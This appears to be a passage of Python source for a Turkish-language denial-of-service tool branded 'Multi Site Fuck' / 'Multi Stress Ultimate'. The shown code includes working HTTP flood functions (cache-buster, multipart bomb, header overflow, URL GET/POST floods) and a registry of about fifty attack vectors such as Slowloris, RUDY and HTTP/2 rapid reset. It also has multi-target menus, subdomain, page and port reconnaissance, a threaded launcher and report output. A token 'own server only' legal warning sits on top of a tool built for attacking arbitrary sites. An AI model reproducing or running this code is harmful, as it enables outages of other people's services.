        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            cb = rs(random.randint(5, 30))
            req = (
                f"GET /?cb={cb} HTTP/1.1\r\n"
                f"Host: {Config.HEDEF_IP}\r\n"
                f"Cache-Control: no-cache, no-store\r\n"
                f"Pragma: no-cache\r\n\r\n"
            )
            s.sendall(req.encode())
            s.close()
            stats.ekle(True, len(req), "CACHE-BUSTER", "sayfa")
        except:
            stats.ekle(False, 0, "CACHE-BUSTER", hata="conn")


def saldiri_multipart_bomb(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            boundary = "----" + rs(20)
            parts = []
            for i in range(random.randint(50, 200)):
                parts.append(
                    f"--{boundary}\r\n"
                    f"Content-Disposition: form-data; name=\"f{i}\"; filename=\"f{i}.txt\"\r\n"
                    f"Content-Type: text/plain\r\n\r\n"
                    + rb(random.randint(100, 500)).decode("latin-1")
                )
            body = ("\r\n".join(parts) + f"\r\n--{boundary}--\r\n").encode("latin-1")
            headers = http_headers(Config.HEDEF_IP, body_len=len(body))
            headers["Content-Type"] = f"multipart/form-data; boundary={boundary}"
            req = http_istek_olustur("POST", "/upload", headers, body)
            s.sendall(req)
            s.close()
            stats.ekle(True, len(req), "MULTIPART-BOMB", "sayfa")
        except:
            stats.ekle(False, 0, "MULTIPART-BOMB", hata="conn")


def saldiri_header_overflow(thread_id):
    while not Config.DURDUR:
        try:
            s = http_baglanti(Config.HEDEF_IP, rport())
            if not s:
                continue
            headers_extra = "".join(
                f"X-Custom-{i}-{rs(6)}: {rb(50).hex()}\r\n"
                for i in range(1000)
            )
            req = (
                f"GET / HTTP/1.1\r\n"
                f"Host: {Config.HEDEF_IP}\r\n"
                f"{headers_extra}\r\n"
            )
            s.sendall(req.encode())
            s.close()
            stats.ekle(True, len(req), "HEADER-OVERFLOW", "sayfa")
        except:
            stats.ekle(False, 0, "HEADER-OVERFLOW", hata="conn")


def url_http_get(url):
    while not Config.DURDUR:
        try:
            parsed = urlparse(url)
            hedef = parsed.hostname
            port = parsed.port or (443 if parsed.scheme == "https" else 80)
            use_ssl = parsed.scheme == "https"
            path = parsed.path or "/"
            s = http_baglanti(hedef, port, use_ssl=use_ssl)
            if not s:
                stats.ekle(False, 0, "URL-GET", hata="conn")
                continue
            headers = http_headers(hedef)
            req = http_istek_olustur("GET", path, headers)
            s.sendall(req)
            s.close()
            stats.ekle(True, len(req), "URL-GET", "sayfa")
        except:
            stats.ekle(False, 0, "URL-GET", hata="conn")


def url_http_post(url):
    while not Config.DURDUR:
        try:
            parsed = urlparse(url)
            hedef = parsed.hostname
            port = parsed.port or (443 if parsed.scheme == "https" else 80)
            use_ssl = parsed.scheme == "https"
            path = parsed.path or "/"
            s = http_baglanti(hedef, port, use_ssl=use_ssl)
            if not s:
                stats.ekle(False, 0, "URL-POST", hata="conn")
                continue
            body = rb(Config.PAKET_BOYUT)
            headers = http_headers(hedef, body_len=len(body))
            req = http_istek_olustur("POST", path, headers, body)
            s.sendall(req)
            s.close()
            stats.ekle(True, len(req), "URL-POST", "sayfa")
        except:
            stats.ekle(False, 0, "URL-POST", hata="conn")


LAYER7_SALDIRILAR = [
    ("HTTP-GET", saldiri_http_get),
    ("HTTP-POST", saldiri_http_post),
    ("HTTP-HEAD", saldiri_http_head),
    ("HTTP-OPTIONS", saldiri_http_options),
    ("HTTP-PUT", saldiri_http_put),
    ("HTTP-DELETE", saldiri_http_delete),
    ("HTTP-TRACE", saldiri_http_trace),
    ("HTTP-PATCH", saldiri_http_patch),
    ("HTTP-CONNECT", saldiri_http_connect),
    ("SLOWLORIS", saldiri_slowloris),
    ("SLOW-READ", saldiri_slowread),
    ("RUDY", saldiri_rudy),
    ("CONN-EXHAUST", saldiri_connexhaust),
    ("RANGE-ATTACK", saldiri_range),
    ("BYTE-RANGE", saldiri_byterange),
    ("QUERY-BOMB", saldiri_query),
    ("COOKIE-BOMB", saldiri_cookie),
    ("OVERSIZED", saldiri_oversized),
    ("CHUNKED", saldiri_chunked),
    ("HTTP-PIPELINING", saldiri_pipelining),
    ("HTTP-MISDIRECTED", saldiri_misdirected),
    ("WAF-BYPASS", saldiri_waf_bypass),
    ("HTTP2-FLOOD", saldiri_http2),
    ("H2-RAPID-RESET", saldiri_h2_rapid_reset),
    ("H2-CONTINUATION", saldiri_h2_continuation),
    ("H2-SETTINGS", saldiri_h2_settings),
    ("H2-HPACK-BOMB", saldiri_h2_hpack_bomb),
    ("TLS-HANDSHAKE", saldiri_tls),
    ("TLS-RENEGOTIATION", saldiri_tls_renegotiation),
    ("TLS-BEAST", saldiri_tls_beast),
    ("HTTP-SMUGGLING", saldiri_smuggling),
    ("HTTP-DESYNC", saldiri_desync),
    ("CACHE-POISON", saldiri_cache_poison),
    ("HEADER-INJECTION", saldiri_header_injection),
    ("VERB-TAMPER", saldiri_verb_tamper),
    ("HOST-FUZZ", saldiri_host_fuzz),
    ("URL-FUZZ", saldiri_url_fuzz),
    ("HTTPS-LOWCPS", saldiri_https_lowcps),
    ("JSON-BOMB", saldiri_json_bomb),
    ("XML-BOMB", saldiri_xml_bomb),
    ("ZIP-BOMB", saldiri_zip_bomb),
    ("GRAPHQL-INTRO", saldiri_graphql_intro),
    ("GRAPHQL-DEEP", saldiri_graphql_deep),
    ("WEBSOCKET", saldiri_websocket),
    ("HTTP3-QUIC", saldiri_http3),
    ("CORS-MISCONFIG", saldiri_cors_misconfig),
    ("XFF-CHAIN", saldiri_xff_chain),
    ("CACHE-BUSTER", saldiri_cache_buster),
    ("MULTIPART-BOMB", saldiri_multipart_bomb),
    ("HEADER-OVERFLOW", saldiri_header_overflow),
]


SALDIRILAR = LAYER34_SALDIRILAR + LAYER7_SALDIRILAR


# ============================================================
# RAPOR MOTORU
# ============================================================
class Rapor:
    @staticmethod
    def olustur(snap):
        if not os.path.exists(Config.REPORT_DIR):
            os.makedirs(Config.REPORT_DIR, exist_ok=True)
        ts = dt.now().strftime("%Y%m%d_%H%M%S")
        
        if Config.RAPOR_JSON:
            try:
                path = os.path.join(Config.REPORT_DIR, f"rapor_{ts}.json")
                with open(path, "w", encoding="utf-8") as f:
                    json.dump({
                        "versiyon": VERSION,
                        "kod_adi": CODENAME,
                        "tarih": ts,
                        "hedef": Config.HEDEF_IP,
                        "port": Config.HEDEF_PORT,
                        "thread": Config.THREAD,
                        "sure": Config.SURE,
                        "saldiri_sayisi": len(SALDIRILAR),
                        "istatistikler": {k: v for k, v in snap.items() if k != "saldiri_istatistik"},
                        "saldiri_detay": snap["saldiri_istatistik"],
                    }, f, indent=2, ensure_ascii=False)
                print(f"{R.YESIL}[✓] JSON rapor: {path}{R.SIFIRLA}")
            except Exception as e:
                print(f"{R.KIRMIZI}[✗] JSON rapor: {e}{R.SIFIRLA}")
        
        if Config.RAPOR_TXT:
            try:
                path = os.path.join(Config.REPORT_DIR, f"rapor_{ts}.txt")
                with open(path, "w", encoding="utf-8") as f:
                    f.write("=" * 60 + "\n")
                    f.write(f"MULTI STRESS ULTIMATE v{VERSION} ({CODENAME})\n")
                    f.write(f"Tarih: {ts}\n")
                    f.write("=" * 60 + "\n\n")
                    f.write(f"Hedef: {Config.HEDEF_IP}\n")
                    f.write(f"Port: {Config.HEDEF_PORT}\n")
                    f.write(f"Thread: {Config.THREAD}\n")
                    f.write(f"Süre: {snap['sure']}\n")
                    f.write(f"Toplam: {snap['toplam']:,}\n")
                    f.write(f"Başarılı: {snap['basarili']:,}\n")
                    f.write(f"Başarısız: {snap['basarisiz']:,}\n")
                    f.write(f"Veri: {snap['veri'] / 1048576:.2f} MB\n")
                    f.write(f"Hız: {snap['hiz']:.0f}/s\n\n")
                    f.write("SALDIRI DETAYLARI:\n")
                    for isim, ist in snap['saldiri_istatistik'].items():
                        f.write(f"  {isim:20} {ist['toplam']:>10,} paket | {ist['veri']/1048576:.2f} MB\n")
                print(f"{R.YESIL}[✓] TXT rapor: {path}{R.SIFIRLA}")
            except Exception as e:
                print(f"{R.KIRMIZI}[✗] TXT rapor: {e}{R.SIFIRLA}")
        
        if Config.RAPOR_HTML:
            try:
                path = os.path.join(Config.REPORT_DIR, f"rapor_{ts}.html")
                html = f"""<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>Rapor v{VERSION}</title>
<style>
body{{font-family:monospace;background:#0a0a0a;color:#0f0;padding:20px}}
h1{{color:#f00;text-align:center}}
table{{border-collapse:collapse;width:100%;margin:20px 0}}
th,td{{border:1px solid #333;padding:8px;text-align:left}}
th{{background:#1a1a1a;color:#0ff}}
tr:nth-child(even){{background:#111}}
</style></head><body>
<h1>💀 Multi Stress Ultimate v{VERSION} Raporu</h1>
<p><b>Tarih:</b> {ts}</p>
<p><b>Hedef:</b> {Config.HEDEF_IP}:{Config.HEDEF_PORT}</p>
<p><b>Thread:</b> {Config.THREAD} | <b>Süre:</b> {snap['sure']}</p>
<h2>Genel</h2><table>
<tr><th>Metrik</th><th>Değer</th></tr>
<tr><td>Toplam</td><td>{snap['toplam']:,}</td></tr>
<tr><td>Başarılı</td><td>{snap['basarili']:,}</td></tr>
<tr><td>Başarısız</td><td>{snap['basarisiz']:,}</td></tr>
<tr><td>Veri</td><td>{snap['veri']/1048576:.2f} MB</td></tr>
<tr><td>Hız</td><td>{snap['hiz']:.0f}/s</td></tr>
</table>
<h2>Saldırı Detayları</h2><table>
<tr><th>Saldırı</th><th>Paket</th><th>Veri (MB)</th><th>Hata %</th></tr>
"""
                for isim, ist in sorted(snap['saldiri_istatistik'].items(), key=lambda x: -x[1]['toplam']):
                    oran = (ist['basarisiz'] / ist['toplam'] * 100) if ist['toplam'] > 0 else 0
                    html += f"<tr><td>{isim}</td><td>{ist['toplam']:,}</td><td>{ist['veri']/1048576:.2f}</td><td>{oran:.1f}%</td></tr>\n"
                html += "</table></body></html>"
                with open(path, "w", encoding="utf-8") as f:
                    f.write(html)
                print(f"{R.YESIL}[✓] HTML rapor: {path}{R.SIFIRLA}")
            except Exception as e:
                print(f"{R.KIRMIZI}[✗] HTML rapor: {e}{R.SIFIRLA}")
        
        if Config.RAPOR_CSV:
            try:
                import csv
                path = os.path.join(Config.REPORT_DIR, f"rapor_{ts}.csv")
                with open(path, "w", newline="", encoding="utf-8") as f:
                    writer = csv.writer(f)
                    writer.writerow(["Saldırı", "Toplam", "Başarılı", "Başarısız", "Veri (MB)"])
                    for isim, ist in snap['saldiri_istatistik'].items():
                        writer.writerow([
                            isim, ist['toplam'],
                            ist['toplam'] - ist['basarisiz'],
                            ist['basarisiz'],
                            round(ist['veri'] / 1048576, 2)
                        ])
                print(f"{R.YESIL}[✓] CSV rapor: {path}{R.SIFIRLA}")
            except Exception as e:
                print(f"{R.KIRMIZI}[✗] CSV rapor: {e}{R.SIFIRLA}")


# ============================================================
# CLI — BANNER & İSTATİSTİK PANELİ
# ============================================================
def banner():
    print(f"""{R.KIRMIZI}{R.KALIN}
╔══════════════════════════════════════════════════════════════════════════════╗
║                                                                              ║
║   💀💀💀  MULTI SİTE FUCK v{VERSION} — {CODENAME} EDITION  💀💀💀           ║
║                                                                              ║
║   @zeus_ill3gal | @Utanmazsiniz                                             ║
║   2026 Edition • {len(SALDIRILAR)} Attack Vectors • Advanced WAF Bypass          ║
║                                                                              ║
║   ⚠️  SADECE KENDİ SUNUCUNA KULLAN! TCK 244!                                 ║
║                                                                              ║
╚══════════════════════════════════════════════════════════════════════════════╝{R.SIFIRLA}
""")


def istatistik_paneli():
    """Sürekli istatistik gösterir"""
    while not stats.durdur:
        try:
            time.sleep(1)
            stats.guncelle_anlik_hiz()
            snap = stats.snapshot()
            clear_screen()
            banner()
            print(f"""
{R.CYAN}═══════════════════════════════════════════════════════════════{R.SIFIRLA}
{R.BEYAZ}  HEDEF:{R.SIFIRLA}  {R.YESIL}{Config.HEDEF_IP}:{Config.HEDEF_PORT or 'RND'}{R.SIFIRLA}
{R.BEYAZ}  THREAD:{R.SIFIRLA} {Config.THREAD}  {R.BEYAZ}SÜRE:{R.SIFIRLA} {snap['sure']}
{R.CYAN}═══════════════════════════════════════════════════════════════{R.SIFIRLA}

{R.SARI}  📊 İSTATİSTİKLER{R.SIFIRLA}
  Toplam:       {R.BEYAZ}{snap['toplam']:,}{R.SIFIRLA}
  Başarılı:     {R.YESIL}{snap['basarili']:,}{R.SIFIRLA}
  Başarısız:    {R.KIRMIZI}{snap['basarisiz']:,}{R.SIFIRLA}
  Veri:         {R.MOR}{boyut_format(snap['veri'])}{R.SIFIRLA}
  Ort. Hız:     {R.SARI}{snap['hiz']:.0f}/s{R.SIFIRLA}
  Anlık Hız:    {R.YESIL}{snap['anlik_hiz']:.0f}/s{R.SIFIRLA}
  Peak Hız:     {R.TURUNCU if hasattr(R, 'TURUNCU') else R.SARI}{snap['peak_hiz']:.0f}/s{R.SIFIRLA}
  WAF Block:    {R.KIRMIZI}{snap['waf_block']:,}{R.SIFIRLA}
  Port Hit:     {R.MAVI}{snap['port_hit']:,}{R.SIFIRLA}
  Sayfa Hit:    {R.CYAN}{snap['sayfa_hit']:,}{R.SIFIRLA}

{R.GRI}  [CTRL+C ile durdur]{R.SIFIRLA}
""")
        except:
            break


# ============================================================
# CLI — MENÜLER
# ============================================================
def menu_hedef():
    clear_screen()
    banner()
    print(f"{R.CYAN}═══ HEDEF BELİRLEME ═══{R.SIFIRLA}\n")
    hedef = input(f"{R.YESIL}[?] Hedef (IP/Domain/URL): {R.SIFIRLA}").strip()
    if not hedef:
        return False
    
    ip, port = ip_cozumle(hedef)
    if not ip:
        print(f"{R.KIRMIZI}[!] Geçersiz hedef: {hedef}{R.SIFIRLA}")
        input(f"{R.SARI}[?] ENTER...{R.SIFIRLA}")
        return False
    
    Config.HEDEF_IP = ip
    Config.HEDEF_HOSTNAME = hedef
    Config.HEDEF_PORT = port
    
    # Port sor
    port_str = input(f"{R.YESIL}[?] Port (boş=rastgele, mevcut={port}): {R.SIFIRLA}").strip()
    if port_str.isdigit():
        Config.HEDEF_PORT = int(port_str)
    
    print(f"{R.YESIL}[✓] Hedef: {ip}:{Config.HEDEF_PORT or 'RND'}{R.SIFIRLA}")
    time.sleep(1)
    return True


def menu_coklu_hedef():
    clear_screen()
    banner()
    print(f"{R.CYAN}═══ ÇOKLU HEDEF ═══{R.SIFIRLA}")
    print(f"{R.GRI}Her satıra bir URL/IP/Domain. Bitirmek için boş satır.{R.SIFIRLA}\n")
    hedefler = []
    while True:
        h = input(f"{R.YESIL}[{len(hedefler)+1}] {R.SIFIRLA}").strip()
        if not h:
            break
        if not h.startswith(("http://", "https://")):
            h = "http://" + h
        hedefler.append(h)
    if hedefler:
        Config.HEDEFLER = hedefler
        ip, port = ip_cozumle(hedefler[0])
        if ip:
            Config.HEDEF_IP = ip
            Config.HEDEF_PORT = port
            Config.HEDEF_HOSTNAME = hedefler[0]
            print(f"{R.YESIL}[✓] {len(hedefler)} hedef yüklendi (ana: {ip}){R.SIFIRLA}")
            time.sleep(1)
            return True
    return False


def menu_ayarlar():
    while True:
        clear_screen()
        banner()
        print(f"""{R.CYAN}═══ AYARLAR ═══{R.SIFIRLA}

  {R.YESIL}1){R.SIFIRLA}  Thread Sayısı:          {R.BEYAZ}{Config.THREAD}{R.SIFIRLA}
  {R.YESIL}2){R.SIFIRLA}  Süre (sn, 0=∞):          {R.BEYAZ}{Config.SURE}{R.SIFIRLA}
  {R.YESIL}3){R.SIFIRLA}  Paket Boyutu (KB):       {R.BEYAZ}{Config.PAKET_BOYUT // 1024}{R.SIFIRLA}
  {R.YESIL}4){R.SIFIRLA}  WAF Bypass:              {R.BEYAZ}{'AÇIK' if Config.WAF_BYPASS else 'KAPALI'}{R.SIFIRLA}
  {R.YESIL}5){R.SIFIRLA}  WAF Level (1-4):          {R.BEYAZ}{Config.WAF_LEVEL}{R.SIFIRLA}
  {R.YESIL}6){R.SIFIRLA}  Adaptive Rate:           {R.BEYAZ}{'AÇIK' if Config.ADAPTIVE else 'KAPALI'}{R.SIFIRLA}
  {R.YESIL}7){R.SIFIRLA}  TLS Fingerprint:         {R.BEYAZ}{'AÇIK' if Config.TLS_FINGERPRINT else 'KAPALI'}{R.SIFIRLA}
  {R.YESIL}8){R.SIFIRLA}  Sayfa Keşif:              {R.BEYAZ}{'AÇIK' if Config.SAYFA_KESIF else 'KAPALI'}{R.SIFIRLA}
  {R.YESIL}9){R.SIFIRLA}  Port Keşif:               {R.BEYAZ}{'AÇIK' if Config.PORT_KESIF else 'KAPALI'}{R.SIFIRLA}
  {R.YESIL}10){R.SIFIRLA} Subdomain Keşif:          {R.BEYAZ}{'AÇIK' if Config.SUBDOMAIN_KESIF else 'KAPALI'}{R.SIFIRLA}
  {R.YESIL}11){R.SIFIRLA} Max Veri (MB, 0=∞):       {R.BEYAZ}{Config.MAX_VERI_MB}{R.SIFIRLA}
  {R.YESIL}12){R.SIFIRLA} Süre Limiti (sn, 0=∞):    {R.BEYAZ}{Config.SURE_LIMIT}{R.SIFIRLA}
  {R.YESIL}13){R.SIFIRLA} Rapor Formatları
  {R.YESIL}14){R.SIFIRLA} Config Kaydet
  {R.YESIL}15){R.SIFIRLA} Config Yükle
  {R.YESIL}0){R.SIFIRLA}  Geri
""")
        sec = input(f"\n{R.SARI}[?] Seçim: {R.SIFIRLA}").strip()
        
        if sec == "0":
            return
        elif sec == "1":
            v = input("Thread: ").strip()
            if v.isdigit():
                Config.THREAD = int(v)
        elif sec == "2":
            v = input("Süre: ").strip()
            if v.isdigit():
                Config.SURE = int(v)
        elif sec == "3":
            v = input("Paket KB: ").strip()
            if v.isdigit():
                Config.PAKET_BOYUT = int(v) * 1024
        elif sec == "4":
            Config.WAF_BYPASS = not Config.WAF_BYPASS
        elif sec == "5":
            v = input("WAF Level (1-4): ").strip()
            if v.isdigit() and 1 <= int(v) <= 4:
                Config.WAF_LEVEL = int(v)
        elif sec == "6":
            Config.ADAPTIVE = not Config.ADAPTIVE
        elif sec == "7":
            Config.TLS_FINGERPRINT = not Config.TLS_FINGERPRINT
        elif sec == "8":
            Config.SAYFA_KESIF = not Config.SAYFA_KESIF
        elif sec == "9":
            Config.PORT_KESIF = not Config.PORT_KESIF
        elif sec == "10":
            Config.SUBDOMAIN_KESIF = not Config.SUBDOMAIN_KESIF
        elif sec == "11":
            v = input("Max MB: ").strip()
            if v.isdigit():
                Config.MAX_VERI_MB = int(v)
        elif sec == "12":
            v = input("Süre limiti (sn): ").strip()
            if v.isdigit():
                Config.SURE_LIMIT = int(v)
        elif sec == "13":
            print(f"\n{R.CYAN}JSON: {Config.RAPOR_JSON} | HTML: {Config.RAPOR_HTML} | TXT: {Config.RAPOR_TXT} | CSV: {Config.RAPOR_CSV}{R.SIFIRLA}")
            s = input(f"{R.SARI}[?] Toggle (1=JSON, 2=HTML, 3=TXT, 4=CSV): {R.SIFIRLA}").strip()
            if s == "1": Config.RAPOR_JSON = not Config.RAPOR_JSON
            elif s == "2": Config.RAPOR_HTML = not Config.RAPOR_HTML
            elif s == "3": Config.RAPOR_TXT = not Config.RAPOR_TXT
            elif s == "4": Config.RAPOR_CSV = not Config.RAPOR_CSV
        elif sec == "14":
            if config_kaydet():
                print(f"{R.YESIL}[✓] Config kaydedildi{R.SIFIRLA}")
            else:
                print(f"{R.KIRMIZI}[✗] Hata{R.SIFIRLA}")
            time.sleep(1)
        elif sec == "15":
            if config_yukle():
                print(f"{R.YESIL}[✓] Config yüklendi{R.SIFIRLA}")
            else:
                print(f"{R.KIRMIZI}[✗] Hata{R.SIFIRLA}")
            time.sleep(1)


def menu_saldiri_sec():
    """Saldırı seçim menüsü"""
    while True:
        clear_screen()
        banner()
        print(f"{R.CYAN}═══ SALDIRI SEÇİMİ ═══{R.SIFIRLA}\n")
        print(f"{R.YESIL}0){R.SIFIRLA}  TÜMÜ ({len(SALDIRILAR)})")
        print(f"{R.YESIL}99){R.SIFIRLA} Sadece L3/4")
        print(f"{R.YESIL}88){R.SIFIRLA} Sadece L7")
        print(f"\n{R.SARI}── LAYER 3/4 ──{R.SIFIRLA}")
        for i, (isim, _) in enumerate(LAYER34_SALDIRILAR, 1):
            print(f"  {R.YESIL}{i:2}){R.SIFIRLA} {isim}")
        print(f"\n{R.SARI}── LAYER 7 ──{R.SIFIRLA}")
        start = len(LAYER34_SALDIRILAR)
        for i, (isim, _) in enumerate(LAYER7_SALDIRILAR, start + 1):
            print(f"  {R.YESIL}{i:2}){R.SIFIRLA} {isim}")
        print(f"\n{R.GRI}Virgülle çoklu seçim: örn 1,2,5-10{R.SIFIRLA}")
        
        sec = input(f"\n{R.SARI}[?] Seçim: {R.SIFIRLA}").strip()
        
        if sec == "0" or not sec:
            Config.SALDIRI_TIP = "ALL"
            return
        elif sec == "99":
            Config.SALDIRI_TIP = [s[0] for s in LAYER34_SALDIRILAR]
            print(f"{R.YESIL}[✓] {len(Config.SALDIRI_TIP)} L3/4 saldırı seçildi{R.SIFIRLA}")
            time.sleep(1)
            return
        elif sec == "88":
            Config.SALDIRI_TIP = [s[0] for s in LAYER7_SALDIRILAR]
            print(f"{R.YESIL}[✓] {len(Config.SALDIRI_TIP)} L7 saldırı seçildi{R.SIFIRLA}")
            time.sleep(1)
            return
        
        secilen = set()
        for part in sec.split(","):
            part = part.strip()
            if "-" in part:
                try:
                    a, b = part.split("-")
                    for i in range(int(a), int(b) + 1):
                        if 1 <= i <= len(SALDIRILAR):
                            secilen.add(i - 1)
                except:
                    pass
            elif part.isdigit():
                i = int(part)
                if 1 <= i <= len(SALDIRILAR):
                    secilen.add(i - 1)
        
        if secilen:
            Config.SALDIRI_TIP = [SALDIRILAR[i][0] for i in secilen]
            print(f"{R.YESIL}[✓] {len(secilen)} saldırı seçildi{R.SIFIRLA}")
            time.sleep(1)
            return


def menu_kesif():
    if not Config.HEDEF_IP:
        print(f"{R.KIRMIZI}[!] Önce hedef belirle!{R.SIFIRLA}")
        time.sleep(1)
        return
    
    clear_screen()
    banner()
    print(f"{R.CYAN}═══ KEŞİF ═══{R.SIFIRLA}\n")
    print(f"{R.GRI}Subdomain/Sayfa/Port keşfi başlatılıyor...{R.SIFIRLA}\n")
    
    # Subdomain
    if Config.SUBDOMAIN_KESIF and Config.HEDEF_HOSTNAME:
        parsed = urlparse(Config.HEDEF_HOSTNAME if "://" in Config.HEDEF_HOSTNAME else "http://" + Config.HEDEF_HOSTNAME)
        domain = parsed.hostname
        if domain and "." in domain and not domain.replace(".", "").isdigit():
            log_info(f"Subdomain keşfi: {domain}")
            subs = DNSResolver.subdomain_bul(domain,
                callback=lambda a, i: log_ok(f"  → {a} ({i})"))
            Config.SUBDOMAINLER = subs
            log_ok(f"{len(subs)} subdomain bulundu")
    
    # Sayfa
    if Config.SAYFA_KESIF:
        try:
            scheme = "https" if Config.HEDEF_PORT == 443 else "http"
            url = f"{scheme}://{Config.HEDEF_IP}"
            if Config.HEDEFLER:
                url = Config.HEDEFLER[0]
            log_info(f"Sayfa keşfi: {url}")
            sayfalar = SayfaKesif.kesfet(url,
                callback=lambda u, s: log_ok(f"  → {s} {u}") if s < 400 else None)
            Config.TUM_SAYFALAR = sayfalar
            log_ok(f"{len(sayfalar)} sayfa bulundu")
        except Exception as e:
            log_err(f"Sayfa: {e}")
    
    # Port
    if Config.PORT_KESIF:
        log_info(f"Port taraması: {Config.HEDEF_IP}")
        portlar = PortKesif.tara(Config.HEDEF_IP,
            callback=lambda p: log_ok(f"  → Port {p} açık"))
        Config.PORT_LIST = portlar
        log_ok(f"{len(portlar)} açık port bulundu")
    
    log_ok("Keşif tamamlandı")
    input(f"\n{R.SARI}[?] Devam için ENTER...{R.SIFIRLA}")


def saldiri_calistir():
    """Ana saldırı çalıştırıcı"""
    if not Config.HEDEF_IP:
        print(f"{R.KIRMIZI}[!] Önce hedef belirle!{R.SIFIRLA}")
        time.sleep(1)
        return
    
    # Onay
    print(f"\n{R.KIRMIZI}{R.KALIN}⚠️  SADECE KENDİ SUNUCUNA SALDIR!{R.SIFIRLA}")
    onay = input(f"{R.SARI}[?] Devam? (e/h): {R.SIFIRLA}").strip().lower()
    if onay != "e":
        return
    
    # Sıfırla
    stats.sifirla()
    Config.DURDUR = False
    stats.durdur = False
    Config.BASLANGIC_ZAMANI = time.time()
    
    # Saldırı listesi
    if Config.SALDIRI_TIP == "ALL":
        aktif = SALDIRILAR
    else:
        aktif = [s for s in SALDIRILAR if s[0] in Config.SALDIRI_TIP]
    
    if not aktif:
        print(f"{R.KIRMIZI}[!] Saldırı seçilmedi!{R.SIFIRLA}")
        time.sleep(1)
        return
    
    clear_screen()
    banner()
    log_attack(f"SALDIRI BAŞLATILDI — {len(aktif)} vektör")
    
    # İstatistik thread
    ist = threading.Thread(target=istatistik_paneli, daemon=True)
    ist.start()
    
    # Thread dağılımı
    thread_per = max(1, Config.THREAD // max(1, len(aktif)))
    threads = []
    
    for isim, func in aktif:
        for i in range(thread_per):
            t = threading.Thread(target=func, args=(i,), daemon=True)
            t.start()
            threads.append(t)
    
    # URL bazlı saldırılar
    if Config.HEDEFLER:
        url_per = max(1, thread_per // 4)
        for url in Config.HEDEFLER[:10]:
            for _ in range(url_per):
                t = threading.Thread(target=url_http_get, args=(url,), daemon=True)
                t.start()
                threads.append(t)
            for _ in range(url_per):
                t = threading.Thread(target=url_http_post, args=(url,), daemon=True)
                t.start()
                threads.append(t)
    
    log_ok(f"Toplam {len(threads)} thread aktif")
    
    # Bekle
    try:
        if Config.SURE == 0:
            while not Config.DURDUR:
                time.sleep(1)
                # Limit kontrol
                snap = stats.snapshot()
                if Config.MAX_VERI_MB > 0 and snap['veri'] / 1048576 >= Config.MAX_VERI_MB:
                    log_warn(f"Max veri limiti ({Config.MAX_VERI_MB} MB) aşıldı!")
                    break
                if Config.SURE_LIMIT > 0 and (time.time() - Config.BASLANGIC_ZAMANI) >= Config.SURE_LIMIT:
                    log_warn(f"Süre limiti ({Config.SURE_LIMIT}s) aşıldı!")
                    break
        else:
            time.sleep(Config.SURE)
    except KeyboardInterrupt:
        pass
    
    Config.DURDUR = True
    stats.durdur = True
    log_warn("Durduruluyor...")
    time.sleep(2)
    
    # Rapor
    Rapor.olustur(stats.snapshot())
    
    print(f"\n{R.SARI}[?] Menüye dönmek için ENTER...{R.SIFIRLA}")
    input()


def menu_hakkinda():
    clear_screen()
    banner()
    print(f"""
{R.CYAN}═══════════════════════════════════════════════════════════════
  HAKKINDA
═══════════════════════════════════════════════════════════════{R.SIFIRLA}

{R.BEYAZ}MULTI STRESS ULTIMATE v{VERSION} — {CODENAME} EDITION{R.SIFIRLA}
Build: {BUILD_DATE}
Geliştirici: @zeus_ill3gal | @Utanmazsiniz
2026 Edition

{R.YESIL}Toplam Saldırı:{R.SIFIRLA} {len(SALDIRILAR)}
  • Layer 3/4: {len(LAYER34_SALDIRILAR)}
  • Layer 7:   {len(LAYER7_SALDIRILAR)}

{R.YESIL}Özellikler:{R.SIFIRLA}
  • WAF Bypass (L1-L4)
  • TLS Fingerprint Randomizer
  • HTTP/2 & HTTP/3 (QUIC)
  • Adaptive Rate Control
  • Sayfa/Port/Subdomain Keşif
  • DoH (DNS-over-HTTPS)
  • JSON/TXT/HTML/CSV Rapor
  • Proxy havuzu
  • Canlı istatistik

{R.KIRMIZI}⚠️  YASAL UYARI:{R.SIFIRLA}
  Bu araç SADECE kendi sunucularında test için.
  Başkasına karşı kullanım TCK 244 → 2-6 YIL HAPİS!

""")
    input(f"{R.SARI}[?] ENTER...{R.SIFIRLA}")


def ana_menu():
    while True:
        clear_screen()
        banner()
        
        # Durum
        hedef_str = f"{Config.HEDEF_IP}:{Config.HEDEF_PORT or 'RND'}" if Config.HEDEF_IP else "YOK"
        tip_str = Config.SALDIRI_TIP if isinstance(Config.SALDIRI_TIP, str) else f"{len(Config.SALDIRI_TIP)} seçili"
        
        print(f"""{R.CYAN}═══ ANA MENÜ ═══{R.SIFIRLA}

  {R.YESIL}1){R.SIFIRLA} Hedef Belirle          {R.GRI}[{hedef_str}]{R.SIFIRLA}
  {R.YESIL}2){R.SIFIRLA} Çoklu Hedef
  {R.YESIL}3){R.SIFIRLA} Ayarlar                {R.GRI}[Thread={Config.THREAD}]{R.SIFIRLA}
  {R.YESIL}4){R.SIFIRLA} Saldırı Tipi Seç       {R.GRI}[{tip_str}]{R.SIFIRLA}
  {R.YESIL}5){R.SIFIRLA} Keşif Yap
  {R.YESIL}6){R.SIFIRLA} {R.KIRMIZI}BAŞLAT{R.SIFIRLA}
  {R.YESIL}7){R.SIFIRLA} Hakkında
  {R.YESIL}0){R.SIFIRLA} Çıkış
""")
        sec = input(f"\n{R.SARI}[?] Seçim: {R.SIFIRLA}").strip()
        
        if sec == "1":
            menu_hedef()
        elif sec == "2":
            menu_coklu_hedef()
        elif sec == "3":
            menu_ayarlar()
        elif sec == "4":
            menu_saldiri_sec()
        elif sec == "5":
            menu_kesif()
        elif sec == "6":
            saldiri_calistir()
        elif sec == "7":
            menu_hakkinda()
        elif sec == "0":
            print(f"{R.YESIL}Görüşürüz! 👋{R.SIFIRLA}")
            return


# ============================================================
# GİRİŞ NOKTASI
# ============================================================
def sinyal_yakala(sig, frame):
    print(f"\n{R.KIRMIZI}[!] Durduruluyor...{R.SIFIRLA}")
    Config.DURDUR = True
    stats.durdur = True

signal.signal(signal.SIGINT, sinyal_yakala)


def main():
    try:
        ana_menu()
    except KeyboardInterrupt:
        Config.DURDUR = True
        stats.durdur = True
        print(f"\n{R.KIRMIZI}[!] Durduruldu!{R.SIFIRLA}")
    except Exception as e:
        print(f"{R.KIRMIZI}[!] Kritik hata: {e}{R.SIFIRLA}")
        traceback.print_exc()


if __name__ == "__main__":
    main()